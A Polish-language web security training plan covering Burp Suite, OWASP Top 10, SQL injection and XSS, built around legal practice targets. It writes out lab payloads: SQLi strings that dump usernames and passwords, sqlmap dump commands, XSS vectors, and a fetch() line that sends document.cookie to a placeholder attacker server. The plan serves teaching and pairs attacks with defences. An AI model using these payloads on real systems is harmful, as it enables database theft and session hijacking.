# Tydzień 9: Burp Suite i OWASP Top 10
pojęcia: proxy przechwytujące, Burp (Proxy, Repeater, Intruder, Decoder), zakres (scope), przechwytywanie żądań, OWASP Top 10, mapowanie aplikacji
film: PortSwigger — getting started with Burp Suite | https://www.youtube.com/results?search_query=portswigger+burp+suite+getting+started
projekt: Ściąga „Burp Suite” (`20-Sciagi/burp.md`) + konfiguracja środowiska do testów web

## Pon: Konfiguracja Burp Suite
cel: Masz Burpa z przeglądarką, przechwytujesz i modyfikujesz żądania.
### Blok 1
1. Burp Community jest w Kali (`burpsuite`). Uruchom, „Temporary project”, „Use Burp defaults”.
2. Zakładka Proxy → Intercept. Otwórz wbudowaną przeglądarkę Burpa („Open Browser”) — ma już ustawione proxy i certyfikat.
3. Wejdź na `http://testphp.vulnweb.com` (legalny cel treningowy Acunetix). Przechwyć żądanie, kliknij „Forward”, obejrzyj je.
### Blok 2
1. Wyślij żądanie do Repeatera (`Ctrl+R`). Zmień parametr, kliknij „Send”, porównaj odpowiedzi.
2. Ustaw scope: Target → prawy klik na host → „Add to scope”, zaznacz „show only in-scope”. Dzięki temu nie zaśmiecasz historii.
3. HTTP history (Proxy → HTTP history): przejrzyj wszystkie żądania, które zrobiła przeglądarka.
### Źródła
- kurs: PortSwigger — Burp Suite basics | https://portswigger.net/burp/documentation/desktop/getting-started
- lab: TryHackMe — Burp Suite: The Basics (darmowy) | https://tryhackme.com/room/burpsuitebasics
- narzędzie: testphp.vulnweb.com (legalny cel) | http://testphp.vulnweb.com
### Zapamiętaj
- Repeater to Twoje główne narzędzie: wyślij, zmień, wyślij ponownie, porównaj.
- Scope ogranicza Burpa do celów, które wolno testować — ustaw go zawsze.
### Zanotuj
- Ściąga Burp: do czego służy Proxy, Repeater, Intruder, Decoder, Comparer.

## Wt: Repeater, Intruder i Decoder
cel: Automatyzujesz wysyłanie wielu żądań i kodujesz/dekodujesz dane w Burpie.
### Blok 1
1. Przejdź labę „Apprentice” PortSwiggera do rozgrzewki (np. z sekcji „Access control” — prosty IDOR), używając wyłącznie Repeatera.
2. Comparer: wyślij dwie odpowiedzi do Comparera i zobacz różnice słowo po słowie.
### Blok 2
1. Intruder (w Community jest spowolniony — to wystarczy do nauki): zaznacz parametr jako pozycję, typ ataku „Sniper”, wczytaj krótką listę i uruchom.
2. Sortuj wyniki po długości odpowiedzi i statusie — tak znajdujesz „inną” odpowiedź (np. udane logowanie).
3. Decoder/Inspector: zakoduj i odkoduj base64, URL, HTML. Porównaj z CyberChef.
### Źródła
- lab: PortSwigger Web Security Academy (darmowe labki) | https://portswigger.net/web-security
- docs: Burp Intruder | https://portswigger.net/burp/documentation/desktop/tools/intruder
- lab: TryHackMe — Burp Suite: Repeater | https://tryhackme.com/room/burpsuiterepeater
### Zapamiętaj
- Intruder Sniper = jedna lista, jedna pozycja; świetny do zgadywania wartości i fuzzingu.
- Różnice w długości/statusie odpowiedzi zdradzają udany atak.
### Zanotuj
- Typy ataków Intrudera (Sniper, Battering ram, Pitchfork, Cluster bomb) w jednym zdaniu każdy.

## Śr: Skrypt — proxy i powtarzalne żądania
cel: Łączysz Pythona z Burpem i rozumiesz, jak programowo wysyłać żądania przez proxy.
### Blok 1
1. W `requests` przepuść ruch przez Burpa: `proxies={"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}`, `verify=False`.
2. Wyślij żądanie do testphp.vulnweb.com i zobacz je w HTTP history Burpa. Teraz możesz debugować własne skrypty, podglądając je w Burpie.
### Blok 2
1. Napisz `req.py`, który wysyła to samo żądanie z listą wartości parametru i wypisuje status + długość odpowiedzi (własny mini-Intruder).
2. Dodaj `time.sleep`, żeby nie zalewać celu, i nagłówek `User-Agent` opisujący, że to test.
### Źródła
- docs: Requests — proxy | https://requests.readthedocs.io/en/latest/user/advanced/#proxies
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: HackTricks — Web pentesting methodology | https://hacktricks.wiki/en/pentesting-web/web-vulnerabilities-methodology.html
### Zapamiętaj
- Przepuszczanie skryptów przez Burpa to najszybszy sposób na zrozumienie, co naprawdę wysyłają.
- Zawsze dawaj przerwy między żądaniami i nagłówek identyfikujący test.
### Zanotuj
- Szablon `req.py` z proxy do Burpa.

## Czw: OWASP Top 10 — mapa terenu
cel: Znasz 10 kategorii OWASP i potrafisz przypisać do nich konkretne podatności.
### Blok 1
1. Przeczytaj [OWASP Top 10](https://owasp.org/www-project-top-ten/) — po jednym akapicie na kategorię (A01–A10).
2. Dla każdej kategorii zapisz: nazwa, jedno zdanie „na czym polega”, jeden przykład. To Twoja mapa na cały etap 2.
### Blok 2
1. Otwórz Juice Shop i tablicę wyników — wyzwania są oznaczone kategoriami OWASP. Zobacz, jak teoria mapuje się na praktykę.
2. Rozwiąż 3 wyzwania 1★ z różnych kategorii i dopisz je do swojej mapy.
### Źródła
- docs: OWASP Top 10 | https://owasp.org/www-project-top-ten/
- docs: OWASP WSTG (przewodnik testowania) | https://owasp.org/www-project-web-security-testing-guide/
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
### Zapamiętaj
- A01 Broken Access Control i A03 Injection to najczęstsze źródła realnych zgłoszeń.
- OWASP Top 10 to język, którym opiszesz znaleziska w raporcie i zgłoszeniu bug bounty.
### Zanotuj
- Mapa OWASP Top 10: 10 kategorii, po jednym zdaniu i przykładzie.

## Sob: Pełne mapowanie aplikacji
cel: Przeprowadzasz systematyczny rekonesans aplikacji webowej od zera.
### Blok 1
1. Cel: Juice Shop lub testphp.vulnweb.com. Przejdź całą aplikację ręcznie, klikając wszystko — Burp zbiera mapę w Target → Site map.
2. Zidentyfikuj: technologie (Wappalyzer albo nagłówki), punkty wejścia (formularze, parametry URL, API), role (gość, user, admin).
### Blok 2
1. Odkryj ukryte ścieżki: `ffuf -u http://CEL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt`.
2. Znajdź API: w DevTools → Network filtruj XHR/Fetch. Zapisz endpointy i metody.
### Blok 3
1. Zbuduj „mapę ataku”: tabela endpoint → metoda → parametry → rola → możliwe podatności do sprawdzenia w kolejnych tygodniach.
2. Oznacz 3 najciekawsze miejsca (np. upload, logowanie, parametr `id`) jako priorytety.
### Blok 4
1. Dokończ mapę i zapisz ją w notatce powiązanej z tym tygodniem.
2. Jeśli zostało Ci czas: rozwiąż jedno dodatkowe wyzwanie 1★ w Juice Shop i dopisz je do mapy OWASP.
### Źródła
- docs: OWASP WSTG — Information Gathering | https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/01-Information_Gathering/
- narzędzie: SecLists | https://github.com/danielmiessler/SecLists
- narzędzie: Wappalyzer | https://www.wappalyzer.com
### Zapamiętaj
- Dobry test zaczyna się od pełnej mapy: każdy parametr to potencjalny punkt wejścia.
- Nowoczesne aplikacje to front + API — testuj jedno i drugie.
### Zanotuj
- Szablon „mapy ataku” aplikacji (endpoint, metoda, parametry, rola, co sprawdzić).

# Tydzień 10: Burp Suite i OWASP Top 10 — pogłębienie
pojęcia: rozszerzenia Burpa, BApp Store, macro i sesje, match & replace, Logger, konfiguracja skanera, metodyka WSTG, severity i CVSS
film: Burp Suite tips & tricks | https://www.youtube.com/results?search_query=burp+suite+tips+and+tricks
projekt: Pierwszy mini-raport jednej podatności (szablon: opis, kroki, wpływ, naprawa) w `30-Writeupy`

## Pon: Rozszerzenia i wygoda pracy
cel: Dostosowujesz Burpa pod siebie i korzystasz z rozszerzeń społeczności.
### Blok 1
1. BApp Store (Extensions): zainstaluj „Logger++”, „Autorize”, „Param Miner” (potrzebny Jython dla niektórych — ustaw w Settings).
2. Match & Replace (Proxy settings): automatycznie podmieniaj np. User-Agent w każdym żądaniu.
### Blok 2
1. Autorize: narzędzie do testowania kontroli dostępu — zapiszesz sesję usera i sprawdzisz, co widzi admin. Wrócisz do niego w tygodniu 15.
2. Param Miner: szuka ukrytych parametrów. Uruchom na jednym endpoincie i zobacz, co znajdzie.
### Źródła
- docs: Burp BApp Store | https://portswigger.net/bappstore
- narzędzie: Autorize | https://github.com/PortSwigger/autorize
- lab: TryHackMe — Burp Suite: Extensions | https://tryhackme.com/room/burpsuiteextensions
### Zapamiętaj
- Autorize i Param Miner oszczędzają godziny przy kontroli dostępu i ukrytych parametrach.
- Match & Replace utrzymuje spójne nagłówki w całej sesji testowej.
### Zanotuj
- Lista 3 rozszerzeń, które instalujesz zawsze, i do czego służą.

## Wt: Metodyka WSTG w praktyce
cel: Pracujesz według przewodnika OWASP, a nie „na czuja”.
### Blok 1
1. Otwórz [WSTG](https://owasp.org/www-project-web-security-testing-guide/) i przejrzyj spis treści: to lista wszystkiego, co można przetestować.
2. Wybierz rozdział „Authentication Testing” i przejdź jego checklistę na Juice Shop.
### Blok 2
1. Dla każdego testu z checklisty zapisz: co sprawdzałeś, wynik, dowód. To zalążek metodyki, której użyjesz w bug bounty.
2. Porównaj swoją metodę z [wersją kieszonkową WSTG Checklist](https://github.com/tanprathan/OWASP-Testing-Checklist).
### Źródła
- docs: OWASP WSTG | https://owasp.org/www-project-web-security-testing-guide/
- docs: WSTG Checklist | https://github.com/tanprathan/OWASP-Testing-Checklist
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
### Zapamiętaj
- Metodyka = checklista, dzięki której nic nie pomijasz i każdy test ma dowód.
- WSTG to darmowy, kompletny spis testów dla aplikacji webowych.
### Zanotuj
- Twoja skrócona checklista testowania (10–15 punktów na start).

## Śr: Severity, CVSS i wpływ
cel: Oceniasz, jak groźna jest podatność, i opisujesz jej wpływ językiem biznesu.
### Blok 1
1. Przeczytaj, jak liczy się [CVSS](https://www.first.org/cvss/calculator/3.1). Policz wektor dla przykładu: SQLi bez logowania dający dane z bazy.
2. Zapisz różnicę: severity techniczne (CVSS) vs wpływ biznesowy (co traci firma).
### Blok 2
1. Weź jedną podatność z Juice Shop i napisz mini-raport: tytuł, severity, opis, kroki odtworzenia, wpływ, rekomendacja naprawy.
2. Użyj szablonu, który rozwiniesz w etapie bug bounty i w raporcie na egzamin.
### Źródła
- narzędzie: Kalkulator CVSS 3.1 | https://www.first.org/cvss/calculator/3.1
- docs: Jak pisać dobre raporty (Intigriti) | https://www.intigriti.com/researchers/blog
- artykuł: Bugcrowd VRT (klasyfikacja podatności) | https://bugcrowd.com/vulnerability-rating-taxonomy
### Zapamiętaj
- Raport wart pieniędzy opisuje wpływ, nie tylko technikę: „co atakujący może zrobić firmie”.
- CVSS daje wspólną skalę, ale kontekst biznesowy bywa ważniejszy.
### Zanotuj
- Szablon mini-raportu podatności.

## Czw: Praktyka — seria labów Apprentice
cel: Rozwiązujesz kilka prostych labów PortSwiggera, żeby wejść w rytm.
### Blok 1
1. PortSwigger → wybierz 2 labki „Apprentice” z kategorii, której jeszcze nie znasz (np. „Business logic” albo „Information disclosure”).
2. Rozwiąż je, dokumentując kroki w Burpie (zrzuty żądań z Repeatera).
### Blok 2
1. Trzecia labka Apprentice z innej kategorii.
2. Dla każdej zapisz: kategoria OWASP, na czym polegał błąd, jak się bronić.
### Źródła
- lab: PortSwigger — All labs | https://portswigger.net/web-security/all-labs
- docs: PortSwigger — Information disclosure | https://portswigger.net/web-security/information-disclosure
- docs: PortSwigger — Business logic | https://portswigger.net/web-security/logic-flaws
### Zapamiętaj
- Labki Apprentice budują nawyk: zawsze dokumentuj żądanie, które wykonało atak.
- Information disclosure (komunikaty błędów, pliki kopii) to łatwe, częste zgłoszenia.
### Zanotuj
- Rozwiązania 3 labów z kategorią i obroną.

## Sob: Rekonesans + jedna pełna podatność
cel: Łączysz rekonesans, znalezienie podatności i raport w jednym przejściu.
### Blok 1
1. Na testphp.vulnweb.com albo Juice Shop przeprowadź rekonesans (site map, ukryte ścieżki, parametry).
2. Wybierz jeden punkt wejścia i doprowadź do działającej podatności (dowolnej z poznanych).
### Blok 2
1. Napisz pełny mini-raport tej podatności według swojego szablonu.
2. Sprawdź „Umiem po tygodniu”: skonfigurowany Burp, znasz OWASP Top 10, umiesz opisać podatność.
### Blok 3
1. Uporządkuj ściągę Burp i mapę OWASP. Dopisz pojęcia do powtórki.
### Źródła
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
- docs: OWASP WSTG | https://owasp.org/www-project-web-security-testing-guide/
### Zapamiętaj
- Cały łańcuch: rekonesans → podatność → raport. Tak wygląda prawdziwa praca.
- Jeden dobrze opisany błąd wart jest więcej niż dziesięć „znalazłem, ale nie umiem opisać”.
### Zanotuj
- Twój pierwszy pełny mini-raport (link w Portfolio).

# Tydzień 11: SQL injection
pojęcia: baza SQL, zapytanie SELECT, SQLi, UNION, kolumny i typy, information_schema, komentarze SQL, error-based, instrukcje przygotowane (ochrona)
film: PortSwigger — SQL injection | https://www.youtube.com/results?search_query=portswigger+sql+injection+tutorial
projekt: Writeup wszystkich rozwiązanych labów SQLi + sekcja ściągi „SQLi payloady”

## Pon: Jak działa SQL i skąd bierze się SQLi
cel: Rozumiesz zapytania SQL i mechanizm wstrzyknięcia.
### Blok 1
1. Powtórz SQL: `SELECT * FROM users WHERE username='admin'`. Zobacz, co się stanie, gdy `username` to dane użytkownika wklejone bez ochrony.
2. Przeczytaj [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection) (wstęp i „confirming SQLi”).
### Blok 2
1. Labka „SQL injection vulnerability in WHERE clause allowing retrieval of hidden data”: wstrzyknij `' OR 1=1 --`.
2. Labka logowania: `administrator'--` jako nazwa użytkownika. Prześledź w kodzie (opis labki), dlaczego `--` wyłącza sprawdzanie hasła.
3. Zapisz, czym jest „kontekst”: Twoje dane przerywają napis (`'`) i stają się częścią zapytania.
### Źródła
- docs: PortSwigger — SQL injection | https://portswigger.net/web-security/sql-injection
- lab: PortSwigger — SQLi labs (darmowe) | https://portswigger.net/web-security/sql-injection#sql-injection-labs
- docs: PortSwigger — SQLi cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
### Zapamiętaj
- SQLi powstaje, gdy dane użytkownika trafiają do zapytania jako kod, a nie jako wartość.
- `'--` kończy napis i komentuje resztę zapytania — stąd obejście logowania.
### Zanotuj
- Mechanizm SQLi własnymi słowami + 3 pierwsze payloady.

## Wt: UNION i wyciąganie danych
cel: Używasz ataku UNION, żeby wyciągnąć dane z innych tabel.
### Blok 1
1. Ustal liczbę kolumn: `' ORDER BY 1--`, `2--`, ... aż błąd, albo `' UNION SELECT NULL--`, `NULL,NULL--`.
2. Znajdź kolumny tekstowe: `' UNION SELECT 'a',NULL--`.
### Blok 2
1. Wyciągnij wersję bazy: `' UNION SELECT @@version,NULL--` (MySQL/MSSQL) lub `version()` (PostgreSQL).
2. Wylistuj tabele i kolumny z `information_schema.tables` / `information_schema.columns`.
3. Wyciągnij loginy i hasła: `' UNION SELECT username, password FROM users--`. Rozwiąż odpowiednie labki Practitioner.
### Źródła
- docs: PortSwigger — UNION attacks | https://portswigger.net/web-security/sql-injection/union-attacks
- docs: PortSwigger — examining the database | https://portswigger.net/web-security/sql-injection/examining-the-database
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
### Zapamiętaj
- UNION wymaga tej samej liczby kolumn i zgodnych typów — stąd `ORDER BY`/`NULL`.
- `information_schema` to mapa bazy: tabele i kolumny.
### Zanotuj
- Procedura UNION: liczba kolumn → typy → information_schema → dane.

## Śr: Automatyzacja i sqlmap (ze zrozumieniem)
cel: Piszesz prosty skrypt do SQLi i rozumiesz, co robi sqlmap pod spodem.
### Blok 1
1. Najpierw ręcznie w Pythonie: wyślij `requests.get(url, params={"id": "1' UNION SELECT ..."})` i parsuj odpowiedź.
2. Zrozum, dlaczego ręczne wstrzyknięcie buduje intuicję, a narzędzie tylko przyspiesza.
### Blok 2
1. sqlmap na CELU TRENINGOWYM (testphp.vulnweb.com): `sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch`.
2. Rozbuduj: `--dbs`, potem `-D baza --tables`, `-T tabela --dump`. Czytaj, jaką techniką sqlmap potwierdził podatność.
3. Zasada: sqlmap uruchamiasz tylko na celach z wyraźną zgodą (laby, własne, programy bug bounty w zakresie).
### Źródła
- narzędzie: sqlmap | https://sqlmap.org
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: sqlmap — usage | https://github.com/sqlmapproject/sqlmap/wiki/Usage
### Zapamiętaj
- Najpierw rozumiesz atak ręcznie, dopiero potem używasz narzędzia — inaczej nie opiszesz go w raporcie.
- sqlmap testuje wiele technik; `--batch` przyjmuje domyślne odpowiedzi.
### Zanotuj
- Podstawowe flagi sqlmap i co robią.

## Czw: Blind SQL injection
cel: Wyciągasz dane, gdy aplikacja nie pokazuje wyniku zapytania.
### Blok 1
1. Blind boolean: strona zachowuje się różnie dla prawdy i fałszu. Payload: `' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a`.
2. Rozwiąż labkę „Blind SQL injection with conditional responses”. Zautomatyzuj zgadywanie znak po znaku w Pythonie (to wyszukiwanie binarne z tygodnia 5).
### Blok 2
1. Blind time-based: `'; IF (warunek) WAITFOR DELAY '0:0:5'--` (MSSQL) albo `' AND SLEEP(5)--` (MySQL). Mierz czas odpowiedzi.
2. Rozwiąż labkę time-based. Zapisz, kiedy używasz boolean, a kiedy time-based.
### Źródła
- docs: PortSwigger — Blind SQLi | https://portswigger.net/web-security/sql-injection/blind
- docs: PayloadsAllTheThings — SQLi (blind) | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- film: Blind SQLi wytłumaczone | https://www.youtube.com/results?search_query=blind+sql+injection+explained
### Zapamiętaj
- Blind SQLi = tysiące pytań tak/nie. Bez automatyzacji nie do wykonania.
- Time-based używasz, gdy nawet zachowanie strony się nie zmienia (tylko czas).
### Zanotuj
- Skrypt do blind boolean SQLi z komentarzami.

## Sob: Obrona i pełne labki
cel: Wiesz, jak zapobiegać SQLi, i masz komplet labów Practitioner.
### Blok 1
1. Przeczytaj o obronie: instrukcje przygotowane (prepared statements / parametryzacja), ORM, zasada najmniejszych uprawnień bazy.
2. Napisz w notatce przykład podatnego i bezpiecznego kodu (np. Python + sqlite3 z `?`).
### Blok 2
1. Dokończ pozostałe labki SQLi z PortSwiggera (różne konteksty: cookie, nagłówek, kolejność).
### Blok 3
1. Sprawdź „Umiem po tygodniu”: przechodzisz labki SQLi i tłumaczysz UNION oraz blind.
2. Uzupełnij ściągę payloadów SQLi (per baza: MySQL, PostgreSQL, MSSQL).
### Źródła
- docs: PortSwigger — SQLi prevention | https://portswigger.net/web-security/sql-injection#how-to-prevent-sql-injection
- docs: OWASP — SQLi Prevention Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- lab: PortSwigger — SQLi labs | https://portswigger.net/web-security/sql-injection
### Zapamiętaj
- Jedyna solidna obrona to parametryzacja (prepared statements) — nie filtrowanie znaków.
- Konto bazy dla aplikacji powinno mieć minimalne uprawnienia.
### Zanotuj
- Przykład kodu podatnego vs bezpiecznego.
- Ściąga payloadów SQLi per silnik bazy.

# Tydzień 12: SQL injection — pogłębienie i raport
pojęcia: SQLi w różnych kontekstach, drugorzędowy SQLi (second-order), WAF i obejścia, out-of-band, raport, naprawa, odpowiedzialne zgłaszanie
film: SQLi — zaawansowane techniki | https://www.youtube.com/results?search_query=advanced+sql+injection+techniques
projekt: Pełny raport jednej podatności SQLi (gotowy do portfolio) + dopracowana ściąga

## Pon: SQLi w nietypowych miejscach
cel: Znajdujesz SQLi poza oczywistym parametrem `id`.
### Blok 1
1. Konteksty: nagłówek `User-Agent`, `Referer`, ciasteczko, pole JSON w API, `ORDER BY`. Rozwiąż labkę, gdzie wstrzyknięcie jest w ciasteczku.
2. Zapisz: każdy punkt, w którym Twoje dane trafiają do bazy, to kandydat na SQLi.
### Blok 2
1. Second-order SQLi: dane zapisane teraz, wykonane później (np. przy wyświetlaniu profilu). Przeczytaj opis i prześledź przykład.
2. Zanotuj, dlaczego filtr tylko na wejściu nie wystarcza, gdy dane wracają z bazy.
### Źródła
- docs: PortSwigger — SQLi cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
- docs: HackTricks — SQL injection | https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
### Zapamiętaj
- SQLi szukaj w każdym wejściu: nagłówki, ciasteczka, JSON, `ORDER BY`.
- Second-order: dane są bezpieczne przy zapisie, groźne przy użyciu.
### Zanotuj
- Lista kontekstów SQLi do sprawdzania.

## Wt: WAF i obejścia (koncepcyjnie)
cel: Rozumiesz, czym jest WAF i dlaczego filtrowanie znaków to słaba obrona.
### Blok 1
1. Przeczytaj o typowych obejściach: zmiana wielkości liter, komentarze w środku (`UN/**/ION`), kodowanie, alternatywne składnie.
2. Zrozum sens edukacyjny: to pokazuje, dlaczego „blacklista” nie działa, a parametryzacja tak.
### Blok 2
1. Na labce PortSwiggera z filtrem przećwicz 1–2 obejścia opisane w materiale.
2. W notatce napisz rekomendację dla obrońcy: WAF to warstwa dodatkowa, nie zamiast poprawnego kodu.
### Źródła
- docs: PortSwigger — SQLi | https://portswigger.net/web-security/sql-injection
- docs: OWASP — SQLi Prevention | https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- docs: HackTricks — WAF bypass | https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
### Zapamiętaj
- Każdy filtr oparty na czarnej liście da się obejść; parametryzacja usuwa problem u źródła.
- WAF kupuje czas, nie zastępuje poprawek.
### Zanotuj
- 3 koncepcje obejścia filtra i wniosek dla obrońcy.

## Śr: Narzędzie — tester SQLi
cel: Rozbudowujesz własny skrypt do wykrywania SQLi na liście parametrów.
### Blok 1
1. Skrypt czyta URL i listę parametrów, wysyła payloady wykrywające (np. `'`, `' AND 1=1--`, `' AND 1=2--`) i porównuje odpowiedzi.
2. Oznacz „możliwe SQLi”, gdy odpowiedź dla `1=1` różni się od `1=2`.
### Blok 2
1. Dodaj test time-based: zmierz czas dla `SLEEP(3)` i porównaj z bazowym.
2. Pamiętaj o przerwach i uruchamianiu tylko na celach treningowych. Commit do repo z wyraźnym ostrzeżeniem w README.
### Źródła
- docs: Requests | https://requests.readthedocs.io
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: sqlmap — jako wzór działania | https://github.com/sqlmapproject/sqlmap/wiki
### Zapamiętaj
- Prosty detektor SQLi = porównanie odpowiedzi prawda/fałsz i pomiar czasu.
- Narzędzie piszesz, żeby zrozumieć, nie żeby zastąpić sqlmap.
### Zanotuj
- Kod detektora z komentarzami.

## Czw: Raportowanie SQLi
cel: Piszesz raport, który nadaje się do zgłoszenia w programie bug bounty.
### Blok 1
1. Weź jedną podatność SQLi z labki/celu treningowego i napisz raport: tytuł, severity (CVSS), dotknięty endpoint, kroki odtworzenia (żądania), dowód (ograniczony), wpływ, naprawa.
2. Dowód ograniczaj: pokaż `version()` albo jeden rekord, nie zrzucaj całej bazy — to zasada etyki w bug bounty.
### Blok 2
1. Przeczytaj przykładowe publiczne zgłoszenia SQLi na HackerOne Hacktivity i porównaj styl.
2. Dopracuj swój szablon raportu.
### Źródła
- docs: HackerOne — Hacktivity | https://hackerone.com/hacktivity
- docs: Intigriti — jak pisać raporty | https://www.intigriti.com/researchers/blog
- docs: OWASP — SQLi | https://owasp.org/www-community/attacks/SQL_Injection
### Zapamiętaj
- W bug bounty udowadniasz podatność minimalnym dowodem, nie wyrządzając szkody.
- Dobry raport pozwala zespołowi odtworzyć błąd w 5 minut.
### Zanotuj
- Gotowy raport SQLi (do portfolio) i link.

## Sob: Domknięcie SQLi
cel: Masz komplet labów, działające narzędzie i dopracowany raport.
### Blok 1
1. Dokończ wszystkie pozostałe labki SQLi (Practitioner). Zaznacz, które sprawiły trudność.
### Blok 2
1. Przejrzyj swoje narzędzie i raport; popraw po jednym elemencie.
2. Powtórka: wytłumacz na głos UNION, blind boolean i time-based.
### Blok 3
1. Uzupełnij ściągę SQLi i pojęcia do powtórki.
### Źródła
- lab: PortSwigger — SQLi labs | https://portswigger.net/web-security/sql-injection
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- docs: PortSwigger — cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
### Zapamiętaj
- Po tych dwóch tygodniach SQLi to Twój pierwszy „mocny” temat — wracaj do ściągi na maszynach.
### Zanotuj
- Lista trudnych labów do powtórki za 2 tygodnie.

# Tydzień 13: XSS
pojęcia: XSS, reflected, stored, DOM-based, kontekst (HTML, atrybut, JS, URL), sink i source, kradzież sesji, CSP, kodowanie wyjścia (ochrona)
film: PortSwigger — Cross-site scripting | https://www.youtube.com/results?search_query=portswigger+xss+tutorial
projekt: Ściąga „XSS payloady” + writeup rozwiązanych labów XSS

## Pon: Reflected XSS i konteksty
cel: Rozumiesz, czym jest XSS, i wstrzykujesz skrypt w różnych kontekstach HTML.
### Blok 1
1. Przeczytaj [PortSwigger — XSS](https://portswigger.net/web-security/cross-site-scripting). Trzy typy: reflected, stored, DOM.
2. Labka „Reflected XSS into HTML context with nothing encoded”: `<script>alert(1)</script>`. Zrozum: Twoje dane wracają w HTML bez kodowania.
### Blok 2
1. Kontekst atrybutu: `"><script>alert(1)</script>` albo `" onmouseover="alert(1)`. Rozwiąż odpowiednią labkę.
2. Zapisz pojęcia source (skąd dane) i sink (gdzie trafiają) — kluczowe przy DOM XSS.
### Źródła
- docs: PortSwigger — XSS | https://portswigger.net/web-security/cross-site-scripting
- lab: PortSwigger — XSS labs (darmowe) | https://portswigger.net/web-security/cross-site-scripting#cross-site-scripting-labs
- docs: PortSwigger — XSS cheat sheet | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
### Zapamiętaj
- XSS = wykonanie Twojego JavaScriptu w przeglądarce innego użytkownika.
- Payload zależy od kontekstu: HTML, atrybut, JS, URL — najpierw ustal kontekst.
### Zanotuj
- Trzy typy XSS i payload na każdy kontekst.

## Wt: Stored i DOM-based XSS
cel: Wstrzykujesz trwały XSS i rozumiesz XSS po stronie klienta (DOM).
### Blok 1
1. Stored XSS: komentarz/profil zapisuje payload, który wykonuje się u każdego, kto to otworzy. Rozwiąż labkę stored.
2. Zapisz, dlaczego stored jest groźniejszy od reflected (nie wymaga klikania linku).
### Blok 2
1. DOM XSS: podatność jest w JavaScripcie strony. Znajdź source (`location.hash`, `document.URL`) i sink (`innerHTML`, `eval`).
2. Rozwiąż labkę DOM XSS; użyj DevTools → Debugger, by prześledzić przepływ danych.
### Źródła
- docs: PortSwigger — DOM-based XSS | https://portswigger.net/web-security/cross-site-scripting/dom-based
- docs: PortSwigger — stored XSS | https://portswigger.net/web-security/cross-site-scripting/stored
- film: DOM XSS wytłumaczony | https://www.youtube.com/results?search_query=dom+based+xss+explained
### Zapamiętaj
- Stored XSS trafia każdego odwiedzającego — najwyższy wpływ.
- DOM XSS żyje w JS klienta; serwer może nawet nie widzieć payloadu.
### Zanotuj
- Lista source → sink dla DOM XSS.

## Śr: Co można zrobić przez XSS
cel: Rozumiesz wpływ XSS: kradzież sesji, działania w imieniu ofiary, keylogger.
### Blok 1
1. Na labce z przechwytywaniem: wstrzyknij skrypt wysyłający `document.cookie` na Twój serwer (`fetch('//twoj-serwer/?c='+document.cookie)`).
2. Postaw odbiornik: `python3 -m http.server` albo użyj [Burp Collaborator]/interactsh. Zobacz ciasteczko w logu.
### Blok 2
1. Zrozum obronę `HttpOnly`: ciasteczko sesji z tą flagą jest niewidoczne dla JS — XSS go nie ukradnie.
2. Wniosek: XSS pozwala robić w aplikacji wszystko to, co zalogowany użytkownik — nawet bez kradzieży ciasteczka.
### Źródła
- docs: PortSwigger — exploiting XSS | https://portswigger.net/web-security/cross-site-scripting/exploiting
- docs: OWASP — XSS | https://owasp.org/www-community/attacks/xss/
- narzędzie: interactsh (out-of-band) | https://github.com/projectdiscovery/interactsh
### Zapamiętaj
- Wpływ XSS = wszystko, co może zrobić zalogowany użytkownik (akcje, dane, dalszy atak).
- `HttpOnly` blokuje kradzież ciasteczka przez JS, ale nie wszystkie skutki XSS.
### Zanotuj
- Lista możliwych skutków XSS i obrony per skutek.

## Czw: Filtry i obejścia
cel: Omijasz proste filtry XSS i rozumiesz, dlaczego kodowanie wyjścia jest właściwą obroną.
### Blok 1
1. Labki, gdzie niektóre tagi/atrybuty są blokowane: użyj alternatyw (`<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`).
2. Korzystaj z [XSS cheat sheet PortSwiggera](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) — filtruj po dozwolonym tagu/zdarzeniu.
### Blok 2
1. Kontekst JavaScript: wyjście z łańcucha (`'-alert(1)-'`) albo zamknięcie skryptu (`</script>`).
2. Obrona: kodowanie wyjścia zależne od kontekstu + CSP. Zapisz, co robi nagłówek `Content-Security-Policy`.
### Źródła
- docs: PortSwigger — XSS cheat sheet | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- docs: OWASP — XSS Prevention Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- docs: MDN — Content Security Policy | https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
### Zapamiętaj
- Właściwa obrona to kodowanie wyjścia w danym kontekcie, nie blokowanie słowa „script”.
- CSP ogranicza, skąd ładują się skrypty — utrudnia wykorzystanie XSS.
### Zanotuj
